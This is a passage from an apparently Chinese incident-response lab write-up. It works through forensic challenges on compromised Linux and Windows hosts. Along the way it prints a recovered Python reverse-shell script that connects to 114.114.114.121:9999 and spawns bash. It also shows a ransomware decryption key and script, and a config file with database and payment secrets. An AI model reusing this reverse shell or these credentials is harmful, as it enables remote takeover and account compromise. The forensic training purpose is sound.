-rwxr-xr-x. 1 root root  826 Aug  3  2023 1.py
-rw-r--r--. 1 root root  168 Aug  3  2023 Makefile
-rw-r--r--. 1 root root 2941 Aug  3  2023 README.md
-rw-r--r--. 1 root root 3477 Aug  3  2023 processhider.c
-rw-r--r--. 1 root root  243 Aug  3  2023 shell.py
```

```bash
root@xuanji:/tmp/.temp/libprocesshider# cat 1.py
#!/usr/bin/python3

import socket,subprocess,os,sys, time

pidrg = os.fork()
if pidrg > 0:
        sys.exit(0)

os.chdir("/")
os.setsid()
os.umask(0)
drgpid = os.fork()
if drgpid > 0:
        sys.exit(0)

while 1:
        try:
                sys.stdout.flush()
                sys.stderr.flush()
                fdreg = open("/dev/null", "w")
                sys.stdout = fdreg
                sys.stderr = fdreg
                sdregs=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
                sdregs.connect(("114.114.114.121",9999))
                os.dup2(sdregs.fileno(),0)
                os.dup2(sdregs.fileno(),1)
                os.dup2(sdregs.fileno(),2)
                p=subprocess.call(["/bin/bash","-i"])
                sdregs.close()
        except Exception:
                pass
        time.sleep(2)
```

是弹shell(为什么不是shell.py呢)

```
flag{109CCB5768C70638E24FB46EE7957E37}
```

## Q2

参考上面的内容

```
flag{114.114.114.121:9999}
```

## Q3

查找所有具有 SUID 权限的可执行文件，并列出它们的详细信息

```bash
root@xuanji:~# find / -perm -4000 -type f -exec ls -la {} 2>/dev/null \;
-rwsr-xr-x. 1 root root 94792 Nov 23  2016 /bin/mount
-rwsr-xr-x. 1 root root 44168 May  7  2014 /bin/ping
-rwsr-xr-x. 1 root root 44680 May  7  2014 /bin/ping6
-rwsr-xr-x. 1 root root 36936 May 16  2017 /bin/su
-rwsr-xr-x. 1 root root 69120 Nov 23  2016 /bin/umount
-rwsr-xr-x. 1 root root 46424 May 16  2017 /usr/bin/chfn
-rwsr-xr-x. 1 root root 41336 May 16  2017 /usr/bin/chsh
-rwsr-xr-x. 1 root root 229992 Jan  6  2014 /usr/bin/find
-rwsr-xr-x. 1 root root 72280 May 16  2017 /usr/bin/gpasswd
-rwsr-xr-x. 1 root root 36592 May 16  2017 /usr/bin/newgrp
-rwsr-xr-x. 1 root root 47032 May 16  2017 /usr/bin/passwd
-rwsr-xr-x. 1 root root 155008 May 29  2017 /usr/bin/sudo
-rwsr-xr-x. 1 root root 10240 Mar 27  2017 /usr/lib/eject/dmcrypt-get-device
-rwsr-xr-x. 1 root root 440416 Mar  4  2019 /usr/lib/openssh/ssh-keysign
```

```
flag{7FD5884F493F4AAF96ABEE286EE04120}
/usr/bin/find
```

## Q4

`opt`通常用于通常用于安装**第三方软件**或**自定义程序**，不是系统默认二进制文件的位置。

```bash
root@xuanji:~# cd /opt
root@xuanji:/opt# ls
root@xuanji:/opt# ls /
1.log  bin  boot  core  dev  etc  home  lib  lib64  media  mnt  opt  proc  root  run  sbin  srv  supervisord.log  supervisord.pid  sys  tmp  usr  var
root@xuanji:/opt# ls -al
total 16
drwxr-xr-x. 1 root root    30 Aug  3  2023 .
drwxr-xr-x. 1 root root    85 Mar  4 14:11 ..
drwxr-xr-x. 3 ctf  1000 16384 Aug  3  2023 .cymothoa-1-beta
root@xuanji:/opt# cd .cymothoa-1-beta
root@xuanji:/opt/.cymothoa-1-beta# ls
Makefile  bgrep.c  cymothoa    cymothoa.h             payloads    personalization.h  syscalls.txt  udp_server.c
bgrep     core     cymothoa.c  hexdump_to_cstring.pl  payloads.h  syscall_code.pl    udp_server
```

```
/opt/.cymothoa-1-beta/cymothoa
flag{087C267368ECE4FCF422FF733B51AED9}
```

## Q5

```bash
python3 /tmp/.temp/libprocesshider/1.py
root@xuanji:~# which python3
/usr/bin/python3
root@xuanji:~# ls -la /usr/bin/python3
lrwxrwxrwx. 1 root root 9 Mar 23  2014 /usr/bin/python3 -> python3.4
```

```
flag{/usr/bin/python3.4}
```

# 第四章 windows实战-日志分析

```markdown
题目描述：
  某台Windows服务器遭到攻击者入侵，管理员查看发现存在大量rdp爆破的请求，攻击者使用了不同位置的IP(此处模拟)，进行爆破并成功，并成功进入了系统，进入系统后又做了其它危害性操作，请根据各题目完成填写
```

## Q1

```markdown
审计桌面的logs日志，定位所有扫描IP，并提交扫描次数
```

登录之后将log移动到本地

```bash
└─$ cat access.log | awk '{print $1}' | sort | uniq -c | sort -nr
   6331 192.168.150.67
    524 192.168.150.1
    169 127.0.0.1
     54 192.168.150.33
      1 192.168.150.60
```

首先排除`127.0.0.1`去log里面简单进行排查一下

分析后发现

```
6331 192.168.150.67
54 192.168.150.33
```

```
flag{6385}
```

## Q2

```
审计相关日志，提交rdp被爆破失败次数
```

RDP 登录失败通常会记录在 Windows 安全日志中，特别是 **事件ID 4625**（失败的登录事件）

![2025-03-05194159](./images/01.webp)

flag{2594}

## Q3

```markdown
审计相关日志，提交成功登录rdp的远程IP地址，多个以&连接,以从小到大顺序排序提交
```

RDP 成功登录事件的 **事件ID 4624** 表示成功的登录事件(慢慢手查，太卡了)

**FullEventLogView 是一款由 NirSoft 开发的轻量级工具，用于查看和导出 Windows 事件日志的详细信息。它提供了一个直观的界面，方便用户浏览 Windows 系统中的所有事件日志，并支持多种过滤和排序功能。**

```
192.168.150.1
192.168.150.178
192.168.150.128
```

还有的就是本地和127的连接可以排除

```
flag{192.168.150.1&192.168.150.128&192.168.150.178}
```

## Q4

```markdown
提交黑客创建的隐藏账号
```

Windows 系统会在安全日志中记录账户创建的事件。需要关注事件 **ID 4720**（账户创建事件）

![2025-03-05195709](./images/02.png)

```
hacker$
```

## Q5

```
提交黑客创建的影子账号
```

```
hackers$
```

我的建议就是手查，一共就这几个用户

## Q6

```markdown
提交远程shell程序的连接IP+端口，以IP:port方式提交
```

尝试直接进行了**netstat -ano**,但是没有显示ip

![2025-03-05200028](./images/03.png)

看了wp去看了任务计划程序，然后看到有一个定时任务，下载了一个xiaowei.exe拖到桌面分析一下

[VirusTotal - 文件](https://www.virustotal.com/gui/file/2a357e65570114333a1a4bc21eb45d048520f93aab45546a08dd5b917ac33585/behavior)

![2025-03-05200628](./images/04.webp)

```
flag{185.117.118.21:4444}
```

## Q7

```markdown
黑客植入了一个远程shell，审计相关进程和自启动项提交该程序名字
```

```
xiaowei.exe
```

## Q8

```markdown
黑客使用了计划任务来定时执行某shell程序，提交此程序名字
```

![2025-03-05200840](./images/05.png)

```
flag{download.bat}
```

# 第四章 windows实战-向日葵

## Q1

```markdown
通过本地 PC RDP到服务器并且找到黑客首次攻击成功的时间为 为多少,将黑客首次攻击成功的时间为 作为 FLAG 提交(2028-03-26 08:11:25.123);
```

桌面有向日葵，找到源文件位置，看log最大的哪个，先写出的是ip，也就是q2，q1可以看出执行了whoami说明连接成功了

![2025-03-10191905](./images/06.webp)

```
2024-03-26 10:16:25.585
```

## Q2

```markdown
通过本地 PC RDP到服务器并且找到黑客攻击的 IP 为多少,将黑客攻击 IP 作为 FLAG 提交;
```

![2025-03-10191733](./images/07.webp)

```
192.168.31.45
```

## Q3

```markdown
通过本地 PC RDP到服务器并且找到黑客托管恶意程序 IP 为,将黑客托管恶意程序 IP 作为 FLAG 提交;
```

看进行的命令执行，ping了后面的内容，有指定的ip

![2025-03-10192422](./images/08.webp)

```
192.168.31.249
```

## Q4

```markdown
找到黑客解密 DEC 文件,将黑客DEC 文件的 md5 作为 FLAG 提交;
```

先直接搜索DEC文件，发现没有内容，再搜一下txt文件，发现有个qq文件，给了qq号，在玄机一群里面有文件，下载下来

![2025-03-10192606](./images/09.webp)

```bash
┌──(orange㉿Coyano)-[/mnt/d/Tencent/TIM/file]
└─$ md5sum DEC*
5ad8d202f80202f6d31e077fc9b0fc6b  DEC.pem
```

## Q5

```markdown
通过本地 PC RDP到服务器并且解密黑客勒索软件,将桌面加密文件中关键信息作为 FLAG 提交;
```

DEC给了私钥尝试解密

```
N2xTZ2Bsn2Y5lve7KZ36bgsFjqncBs55VO0zkeEIr5Iga/kbegA0BAstotBWnZ16+trNfkzl3apUobodMkC8covEo22p+kWAyVjMRyJ98EQ4Pspr/Y5HIuH0xuvPa82j7b0AMJHkyd2viuymI/mrxjJk2X0xlEE4YVioMLd22+w=

Your files have been encrypted

0sWK8adKSGh1Xaxo6n1mZFoyNDYVokXwkBhxnzxU+MEJIV44u48SdOiFzWLn849hObaP6z26lLtMnXaDUnAPuMh+nF2hw9RoAsur7KYxE8/iY/y4jOEBsHT5wvQldcNfntrDyMUCvrWTUHl2yapUmaIIf2rZsNsqMVJ9puZzp58+FJmulyC7R1C2yoP1jHhsdOkU7htbzUWWsm2ybL+eVpXTFC+i6nuEBoAYhv2kjSgL8qKBFsLKmKQSn/ILRPaRYDFP/srEQzF7Y4yZa4cotpFTdGUVU547Eib/EaNuhTyzgOGKjXl2UYxHM/v0c3lgjO7GDA9eF3a/BBXPAgtK126lUfoGK7iSAhduRt5sRP4=
```

```python
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.backends import default_backend
import base64

# 加载 RSA 私钥
private_key_pem = """
-----BEGIN RSA PRIVATE KEY-----
MIICXQIBAAKBgQDWQqpkHRKtRu66MjTrNZC13A6rIlGaJBd/FYBy4ifiITasCnQE
J9aRTIYQsM5iincecnvY8xGYMg5pVTp6P4fxS4/+1bAEciRXSTCmLI8FeDd3sjOc
HTw82sG0hfnnb0b/LFhbOCk7BgLnpwvSy5za/dtVQFSDbQbQuTBp029AKwIDAQAB
AoGBAKh6952NtvgGhQZpIG+sSUSX6/jqHZzFsKw/7idoatBIKcOS3LO/19udfvZ0
8XVPSGfqwjRQvo8dHXP6juc+Odg1XOLPw4fjjJz9b9dLKCKwtIU3CwA1AmuhYNGp
1OXlHLyUaNVTN3TZN9Dn7txD4gOvLIirqbmhzy/N7PdPF5ThAkEA4MB++5DSY7Kv
MO1uHuxTr/jRy6754Mzgo0fpLBXSB13/nLMxRA6QEbigoAFpsFd36EYMKzftbezB
gx2nphvLUwJBAPQMv730MqCWjaCPLgYRV+oMU6OnOMs6+ALql+I1eVqVfBAt+5De
HMxY7mWdaR9pofzuz+6KkmwRHqKSVw45dMkCQFJ68l76B+vkoFxxVe9tRU0YIE4C
mdtA9NOXSWAPZfOkMHFeZZ8XRRHr0q7FtfasMuoAAuk9bhngQCgREvxnyNcCQGnt
trQecHMfpe2Q+CsOEBi4rP0VsiMUP14UsUQwbbIRvD3Rl6WzotBXsXJNtrk5wmPk
zD//ybo6XA+4cSztZ3ECQQC92ck1XJm7V12SOFqHcNXFoS8tFvgNQXNEahmhJ2wb
xTo0VwUhCeG1n8X5PqRn6Rcsh8YQAt924YrWtcTxrg8g
-----END RSA PRIVATE KEY-----
"""

private_key = serialization.load_pem_private_key(
    private_key_pem.encode(),
    password=None,
    backend=default_backend()
)

# 加密数据（Base64 解码）
encrypted_data = base64.b64decode("N2xTZ2Bsn2Y5lve7KZ36bgsFjqncBs55VO0zkeEIr5Iga/kbegA0BAstotBWnZ16+trNfkzl3apUobodMkC8covEo22p+kWAyVjMRyJ98EQ4Pspr/Y5HIuH0xuvPa82j7b0AMJHkyd2viuymI/mrxjJk2X0xlEE4YVioMLd22+w=")

# 打印加密数据的长度
print("Length of encrypted data:", len(encrypted_data))

# 尝试使用 PKCS1_OAEP 填充模式
try:
    decrypted_data = private_key.decrypt(
        encrypted_data,
        padding.OAEP(
            mgf=padding.MGF1(algorithm=hashes.SHA256()),
            algorithm=hashes.SHA256(),
            label=None
        )
    )
    print("Decrypted data (OAEP):", decrypted_data.decode())
except ValueError:
    print("Decryption with OAEP failed. Trying PKCS1_v1_5...")

    # 尝试使用 PKCS1_v1_5 填充模式
    try:
        decrypted_data = private_key.decrypt(
            encrypted_data,
            padding.PKCS1v15()
        )
        print("Decrypted data (PKCS1_v1_5):", decrypted_data.decode())
    except ValueError:
        print("Decryption with PKCS1_v1_5 also failed.")
        # NXVJSTQUAPGTXKSX
```

得到钥匙之后再进行AES的解密

![2025-03-10194051](./images/10.webp)

# 第五章 Windows 实战-evtx 文件分析

## Q1

```markdown
1.将黑客成功登录系统所使用的IP地址作为Flag值提交；
```

搜索事件`4624`一个个翻

![2025-03-09121606](./images/11.webp)

## Q2

```markdown
2.黑客成功登录系统后修改了登录用户的用户名，将修改后的用户名作为Flag值提交；
```

- **事件ID 4722**: 用户账户被修改。这个事件通常记录了用户账户属性的更改，包括用户名的修改。
- **事件ID 4738**: 用户账户被修改。这个事件通常用于记录用户账户属性的更改，包括用户名的修改。

![2025-03-09122112](./images/12.webp)

```
flag{Adnimistartro}
```

## Q3

```markdown
3.黑客成功登录系统后成功访问了一个关键位置的文件，将该文件名称（文件名称不包含后缀）作为Flag值提交；
```

- **事件ID 4663**：尝试访问文件或目录。

  - 该事件会记录哪个用户访问了哪个文件或目录。
  - 需

    ![2025-03-09122112](./images/12.webp)

    要启用**对象访问审计**（Object Access Auditing)才能记录此事件。

```
flag{SCHEMA}
```

## Q4

```markdown
4.黑客成功登录系统后重启过几次数据库服务，将最后一次重启数据库服务后数据库服务的进程ID号作为Flag值提交；
```

筛选一下mysql，在应用程序这里

![2025-03-09123957](./images/13.webp)

```
flag{8820}
```

## Q5

```
5.黑客成功登录系统后修改了登录用户的用户名并对系统执行了多次重启操作，将黑客使用修改后的用户重启系统的次数作为Flag值提交。
```

**事件ID 1074**：系统已关闭或重启（记录重启的用户和原因）。

![2025-03-09124445](./images/14.webp)

```
flag{3}
```

# 第五章 linux实战-CMS01

## Q1

```markdown
通过本地 PC SSH到服务器并且分析黑客的 IP 为多少,将黑客 IP 作为 FLAG 提交;
```

```bash
[root@ip-10-0-10-1 log]# cat secure |grep "Accepted "|awk '{print $11}'
127.0.0.1
192.168.20.1
192.168.20.1
192.168.20.1
192.168.52.1
36.7.107.206
36.7.107.206
58.218.234.99
58.218.234.99
```

```
flag{192.168.20.1}
```

## Q2

```markdown
通过本地 PC SSH到服务器并且分析黑客修改的管理员密码(明文)为多少,将黑客修改的管理员密码(明文) 作为 FLAG 提交;
```

```markdown
[root@ip-10-0-10-1 log]# netstat -anlupt
Active Internet connections (servers and established)
Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
tcp        0      0 0.0.0.0:12485           0.0.0.0:*               LISTEN      2455/python3
tcp        0      0 0.0.0.0:2222            0.0.0.0:*               LISTEN      1468/sshd
tcp        0      0 0.0.0.0:80              0.0.0.0:*               LISTEN      2086/nginx: master
tcp        0      0 0.0.0.0:8821            0.0.0.0:*               LISTEN      2086/nginx: master
tcp        0      0 0.0.0.0:21              0.0.0.0:*               LISTEN      1574/pure-ftpd (SER
tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      1468/sshd
tcp        0      0 0.0.0.0:888             0.0.0.0:*               LISTEN      2086/nginx: master
tcp        0      0 127.0.0.1:25            0.0.0.0:*               LISTEN      1436/master
tcp        0      0 10.0.10.1:59828         169.254.169.254:80      TIME_WAIT   -
tcp        0      0 10.0.10.1:22            58.218.234.99:21714     ESTABLISHED 2372/sshd: root@pts
tcp6       0      0 :::3306                 :::*                    LISTEN      2270/mysqld
tcp6       0      0 :::2222                 :::*                    LISTEN      1468/sshd
tcp6       0      0 :::21                   :::*                    LISTEN      1574/pure-ftpd (SER
tcp6       0      0 :::22                   :::*                    LISTEN      1468/sshd
tcp6       0      0 ::1:25                  :::*                    LISTEN      1436/master
udp        0      0 0.0.0.0:68              0.0.0.0:*                           1021/dhclient
```

`netstat -anlupt` 是一个用于查看网络连接、路由表、接口统计信息等的命令，有mysql和nginx

```bash
[root@ip-10-0-10-1 ~]# ls /
bin  boot  dev  etc  home  lib  lib64  media  mnt  opt  patch  proc  root  run  sbin  srv  sys  tmp  usr  var  www
[root@ip-10-0-10-1 ~]# cd /www
[root@ip-10-0-10-1 www]# ls
backup  disk.pl  server  wwwlogs  wwwroot
[root@ip-10-0-10-1 www]# cd backup
[root@ip-10-0-10-1 backup]# ls
database  file_history  nginxBak  panel  php56.Bak  php-fpm56.Bak  site
[root@ip-10-0-10-1 backup]# cd ..
[root@ip-10-0-10-1 www]# cd wwwlogs/
[root@ip-10-0-10-1 wwwlogs]# ls
127.0.0.1.error.log  127.0.0.1.log  access.log  go  java  load_balancing  nginx_error.log  nodejs  other  python  request  tcp-access.log  tcp-error.log  waf
[root@ip-10-0-10-1 wwwlogs]# cat access.log
...
127.0.0.1 - - [20/Mar/2024:14:53:16 +0800] "GET /phpmyadmin_28ee99a9e7d063bd/sql.php?db=kaoshi&table=x2_block&server=1&target=&ajax_request=true&ajax_page_request=true&_nocache=1710917594040441271&token=74566976347e3d424344604c33643b4f HTTP/1.1" 200 39014 "-" "BT-Panel"
127.0.0.1 - - [20/Mar/2024:14:53:16 +0800] "GET /phpmyadmin_28ee99a9e7d063bd/index.php?ajax_request=1&recent_table=1&no_debug=true&_nocache=1710917594281142812&token=74566976347e3d424344604c33643b4f HTTP/1.1" 200 5551 "-" "BT-Panel"
```

主要是phpmyadmin看看配置

```bash
[root@ip-10-0-10-1 wwwlogs]# cd ..
[root@ip-10-0-10-1 www]# cd wwwroot/
[root@ip-10-0-10-1 wwwroot]# ls
127.0.0.1  default
[root@ip-10-0-10-1 wwwroot]# cd default/
[root@ip-10-0-10-1 default]# ls
[root@ip-10-0-10-1 default]# cd ..
[root@ip-10-0-10-1 wwwroot]# cd 127.0.0.1/
[root@ip-10-0-10-1 127.0.0.1]# ls
api  app  data  files  index.php  lib  tasks  vendor
[root@ip-10-0-10-1 127.0.0.1]# cat index.php
<?php

session_start();
define("PE_VERSION",'9.0');
define("PEPATH",dirname(__FILE__));
require PEPATH."/lib/init.cls.php";
$ginkgo = new \PHPEMS\ginkgo;
[root@ip-10-0-10-1 127.0.0.1]# cd lib/
[root@ip-10-0-10-1 lib]# ls
alipay.cls.php  ca.cls.php        db.cls.php      face.cls.php   gms.cls.php   init.cls.php    pdosql.cls.php  recog.cls.php     sphinx.cls.php   wechat.cls.php
api.cls.php     category.cls.php  editor.cls.php  files.cls.php  html.cls.php  module.cls.php  pepdo.cls.php   sendmail.cls.php  sql.cls.php      word.cls.php
area.cls.php    cnf.cls.php       ev.cls.php      ftp.cls.php    http.cls.php  oss.cls.php     peqr.cls.php    session.cls.php   strings.cls.php  wxpay.cls.php
baidu.cls.php   config.inc.php    excel.cls.php   gd.cls.php     include       payjs.cls.php   pg.cls.php      smtp.cls.php      tpl.cls.php
[root@ip-10-0-10-1 lib]# cat config.inc.php
<?php

/** 常规常量设置 */
define('DOMAINTYPE','off');
define('CH','exam_');
define('CDO','');
define('CP','/');
define('CRT',180);
define('CS','1hqfx6ticwRxtfviTp940vng!yC^QK^6');//请随机生成32位字符串修改此处值
define('HE','utf-8');
define('PN',10);
define('TIME',time());
if(dirname($_SERVER['SCRIPT_NAME']))
{
    define('WP','http://'.$_SERVER['SERVER_NAME'].dirname($_SERVER['SCRIPT_NAME']).'/');
}
else
{
    define('WP','http://'.$_SERVER['SERVER_NAME'].'/');
}
define('OPENOSS',false);

/**接口加密设置**/
define('APIKEY','356d9abc2532ceb0945b615a922c3370');
define('APIIV','#phpems90iv*');
/**composer开关**/
define('COMPOSER',0);
/** 数据库设置 */
define('SQLDEBUG',0);
define('DB','kaoshi');//MYSQL数据库名
define('DH','127.0.0.1');//MYSQL主机名，不用改
define('DU','kaoshi');//MYSQL数据库用户名
define('DP','5Sx8mK5ieyLPb84m');//MYSQL数据库用户密码
define('DTH','x2_');//系统表前缀，不用改

/** 微信相关设置 */
define('USEWX',false);//微信使用开关，绑定用户，false时不启用
define('WXAUTOREG',false);//微信开启自动注册,设置为false时转向登录和注册页面，绑定openid
define('WXPAY',false);
//define('FOCUSWX',true);//强制引导关注微信
//define('WXQRCODE','qrcode.png');//微信公众号二维码地址
define('EP','@phpems.net');//微信开启自动注册时注册邮箱后缀
define('OPENAPPID','wx7703aa61284598ea');//开放平台账号
define('OPENAPPSECRET','36745ed4d4ea9da9f25e7b3ccd06d5ef');
define('MPAPPID','wx7703aa61284598ea');//小程序账号
define('MPAPPSECRET','36745ed4d4ea9da9f25e7b3ccd06d5ef');
define('WXAPPID','wx6967d8319bfeea19');//公众号账号
define('WXAPPSECRET','4d462a770aebb7460e2284cbd448cee0');
define('WXMCHID','1414206302');//MCHID
define('WXKEY','72653616204d16975931a46f9296092e');

/** 支付宝相关设置 */
define('ALIPAY',false);
/**MD5**/
define('ALIPART','111171660');
define('ALIKEY','os11111117fmljymmcau');
define('ALIACC','[email protected]');
/**RAS2**/
define('ALIAPPID','2016072738');
define('ALIPRIKEY','MIIEogIBAMXsHR2vhl3BqWBbXfDaIcrJgNssIUddVCX6fT9YWiPXCiCeu5M=');
define('ALIPUBKEY','MIIBIjANXRkaDw6wIDAQAB');

/** payjz相关设置 */
define('PAYJSASWX','NO');//使用PAYJZ的微信支付接口代替微信支付，不使用请设置为NO
define('PAYJSMCHID','1551052561');
define('PAYJSKEY','Zz8ks1ZP3UPKeTGi');

?>[root@ip-10-0-10-1 lib]#  mysql -ukaoshi -p5Sx8mK5ieyLPb84m
mysql: [Warning] Using a password on the command line interface can be insecure.
Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 2
Server version: 5.7.44-log Source distribution

Copyright (c) 2000, 2023, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| kaoshi             |
+--------------------+
2 rows in set (0.00 sec)

mysql> use kaoshi;
Database changed

mysql> show tables;
+---------------------+
| Tables_in_kaoshi    |
+---------------------+
| x2_answer           |
| x2_app              |
| x2_area             |
| x2_ask              |
| x2_attach           |
| x2_attachtype       |
| x2_basic            |
| x2_block            |
| x2_category         |
| x2_cequeue          |
| x2_certificate      |
| x2_city             |
| x2_cityarea         |
| x2_cnttouser        |
| x2_comment          |
| x2_config           |
| x2_consumelog       |
| x2_content          |
| x2_coupon           |
| x2_course           |
| x2_coursesubject    |
| x2_docfloder        |
| x2_dochistory       |
| x2_docs             |
| x2_examhistory      |
| x2_exams            |
| x2_examsession      |
| x2_exercise         |
| x2_favor            |
| x2_feedback         |
| x2_knows            |
| x2_log              |
| x2_module           |
| x2_module_fields    |
| x2_navs             |
| x2_openbasics       |
| x2_opencourse       |
| x2_orders           |
| x2_poscontent       |
| x2_position         |
| x2_progress         |
| x2_province         |
| x2_quest2knows      |
| x2_questionanalysis |
| x2_questionrows     |
| x2_questions        |
| x2_questype         |
| x2_record           |
| x2_recorddata       |
| x2_reply            |
| x2_sections         |
| x2_seminar          |
| x2_seminar_content  |
| x2_seminar_elem     |
| x2_seminar_layout   |
| x2_seminar_tpls     |
| x2_session          |
| x2_subject          |
| x2_user             |
| x2_user_group       |
| x2_wxlogin          |
+---------------------+
61 rows in set (0.00 sec)

mysql> SELECT * FROM x2_user_group;
+---------+--------------+---------------+---------------+------------+--------------------+--------------+
| groupid | groupname    | groupmoduleid | groupdescribe | groupright | groupmoduledefault | groupdefault |
+---------+--------------+---------------+---------------+------------+--------------------+--------------+
|       1 | 管理员       |             1 | 管理员        |            |                  1 |            0 |
|       8 | 普通用户     |             9 | 普通用户      |            |                  0 |            1 |
|       9 | 教师         |            12 | 教师          |            |                  0 |            0 |
+---------+--------------+---------------+---------------+------------+--------------------+--------------+
3 rows in set (0.01 sec)

mysql> select * from x2_user;
+--------+------------+-------------+-----------------+----------------+----------------------------------+----------+----------------+-------------+-------------+----------------+-------------+--------------+------------+------------------------------------------------------------------------------------------------------------------------------+--------------------+--------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+-------------+------------+-----------+-------------+---------------------------------------------------------+------------+------------+
| userid | useropenid | userunionid | username        | useremail      | userpassword                     | usercoin | userregip      | userregtime | userlogtime | userverifytime | usergroupid | usermoduleid | useranswer | manager_apps                                                                                                                 | usertruename       | normal_favor | teacher_subjects                                                                                                                                                                             | userprofile | usergender | userphone | useraddress | userphoto                                               | userstatus | normal_sfz |
+--------+------------+-------------+-----------------+----------------+----------------------------------+----------+----------------+-------------+-------------+----------------+-------------+--------------+------------+------------------------------------------------------------------------------------------------------------------------------+--------------------+--------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+-------------+------------+-----------+-------------+---------------------------------------------------------+------------+------------+
|      1 |            | NULL        | peadmin         | [email protected] | f6f6eb5ace977d7e114377cc7098b7e3 |      279 | 127.0.0.1      |  1471795200 |           0 |           NULL |           1 |            0 | NULL       | a:7:{i:0;s:4:"user";i:1;s:7:"content";i:2;s:4:"exam";i:3;s:8:"document";i:4;s:6:"course";i:5;s:4:"bank";i:6;s:8:"autoform";} | 111111111111111111 |              |                                                                                                                                                                                              |             | 男         |           | 信息部      | files/attach/images/content/20230802/16909740072788.jpg |          3 |            |
|      2 |            | NULL        | 教师管理员      | [email protected] | 96e79218965eb72c92a549dd5a330112 |       98 | 127.0.0.1      |  1471795200 |           0 |           NULL |           9 |            0 | NULL       |                                                                                                                              | 213123             |              | a:14:{i:0;s:2:"13";i:1;s:2:"12";i:2;s:1:"5";i:3;s:1:"4";i:4;s:1:"3";i:5;s:1:"1";i:6;s:1:"2";i:7;s:2:"17";i:8;s:2:"15";i:9;s:2:"16";i:10;s:2:"18";i:11;s:2:"19";i:12;s:2:"20";i:13;s:2:"21";} | 77777       |            |           |             |                                                         |          3 |            |
|      3 |            |             | zgsf            | [email protected] | af0c68603004a1b5af4d87a71a813057 |        0 | 192.168.20.131 |  1709795218 |           0 |              0 |           8 |            0 |            |                                                                                                                              |                    |              |                                                                                                                                                                                              |             |            |           |             |                                                         |          0 |            |
|      4 |            |             | zgsfAdmin       | [email protected]  | ed2b3e3ce2425550d8bfdea8b80cc89a |        0 | 192.168.20.131 |  1709796233 |           0 |              0 |           8 |            0 |            |                                                                                                                              |                    |              |                                                                                                                                                                                              |             |            |           |             |                                                         |          0 |            |
+--------+------------+-------------+-----------------+----------------+----------------------------------+----------+----------------+-------------+-------------+----------------+-------------+--------------+------------+------------------------------------------------------------------------------------------------------------------------------+--------------------+--------------+----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------+-------------+------------+-----------+-------------+---------------------------------------------------------+------------+------------+
4 rows in set (0.00 sec)
```

```
f6f6eb5ace977d7e114377cc7098b7e3
flag{Network@2020}
```

## Q3

```markdown
通过本地 PC SSH到服务器并且分析黑客第一次Webshell的连接URL为多少,将黑客第一次Webshell的连接URL作为 FLAG 提交(无需域名flag{xxx.php?abc-app-upload});
```

把流量包下载下来看一下，前面都是这个路由

```markdown
flag{index.php?user-app-register}
```

## Q4

```markdown
通过本地 PC SSH到服务器并且分析黑客Webshell连接密码多少,将黑客Webshell连接密码 作为 FLAG 提交;
```

![2025-03-09131415](./images/15.webp)

先看到了这个，没啥用

分析一下，对于上题的url进行tcp追踪开头就是答案

```
flag{Network2020}
```

## Q5

```markdown
通过本地 PC SSH到服务器并且分析黑客使用的后续上传的木马文件名称为多少,将黑客使用的后续上传的木马文件名称 作为 FLAG 提交;
```

![2025-03-09131731](./images/16.webp)

后面都是这个路由了

```
flag{version2.php}
```

## Q6

```markdown
通过本地 PC SSH到服务器并且分析黑客隐藏的flag2,将黑客使隐藏的flag2 作为 FLAG 提交;
```

先写出来的q7，可以看到历史记录，按照流程跟踪到这

```bash
[root@ip-10-0-10-1 .api]# cat alinotify.php
<?php
namespace PHPEMS;
/*
 * Created on 2013-12-26
 *
 * To change the template for this generated file go to
 * Window - Preferences - PHPeclipse - PHP - Code Templates
 */

define('PEPATH',dirname(dirname(__FILE__)));
class app
{
        public $G;

        public function __construct()
        {

                $this->ev = \PHPEMS\ginkgo::make('ev');
                $this->order = \PHPEMS\ginkgo::make('orders','bank');
        }

        public function run()
        {
                $alipay = \PHPEMS\ginkgo::make('alipay');
                $orderid = $this->ev->get('out_trade_no');
                $order = $this->order->getOrderById($orderid);
                $verify_result = $alipay->alinotify();
                if($verify_result)
                {
                        if($this->ev->get('trade_status') == 'TRADE_FINISHED' ||$this->ev->get('trade_status') == 'TRADE_SUCCESS')
                        {
                                if($order['orderstatus'] != 2)
                                {
                    $this->order->payforOrder($orderid,'alipay');
                                }
                                exit('sucess');
                        }
                        elseif($_POST['trade_status'] == 'WAIT_BUYER_PAY')
                        {
                                exit('fail');
                        }
                        else
                        {
                                exit('fail');
                        }
                }
                else
                {
                        exit('fail');
                }
        }
}

include PEPATH.'/lib/init.cls.php';
$app = new app(new ginkgo);
$app->run();
$flag2 = "flag{bL5Frin6JVwVw7tJBdqXlHCMVpAenXI9In9}";

?>
```

## Q7

```markdown
通过本地 PC SSH到服务器并且分析黑客隐藏的flag3,将黑客使隐藏的flag3 作为 FLAG 提交;
```

用history可以得到

![2025-03-09131913](./images/17.webp)

或者

```bash
[root@ip-10-0-10-1 ~]# find ./ -type f -exec grep "flag{" {} +
./.bash_history:$flag3 = flag{5LourqoFt5d2zyOVUoVPJbOmeVmoKgcy6OZ}
Binary file ./wp matches
```

# 第五章 linux实战-黑链

**黑链（Black Hat SEO Links）** 是指通过不正当手段在网页中植入隐藏的、非法的或恶意的链接，通常用于操纵搜索引擎排名或传播恶意内容。黑链是黑帽 SEO（Black Hat SEO）的一种常见手段，违反了搜索引擎的规则和道德准则

## Q1

```markdown
找到黑链添加在哪个文件 flag 格式 flag{xxx.xxx}
```

```bash
root@ip-10-0-10-3:~# grep -rnw '/var/www/html/' -e '黑链'
/var/www/html/usr/themes/default/header.php:24:<h3 style="text-align:center">模拟黑链</h3>
Binary file /var/www/html/www.tar matches
```

在指定目录中递归搜索包含特定关键词

## Q2

```markdown
webshell的绝对路径 flag{xxxx/xxx/xxx/xxx/}
```

```bash
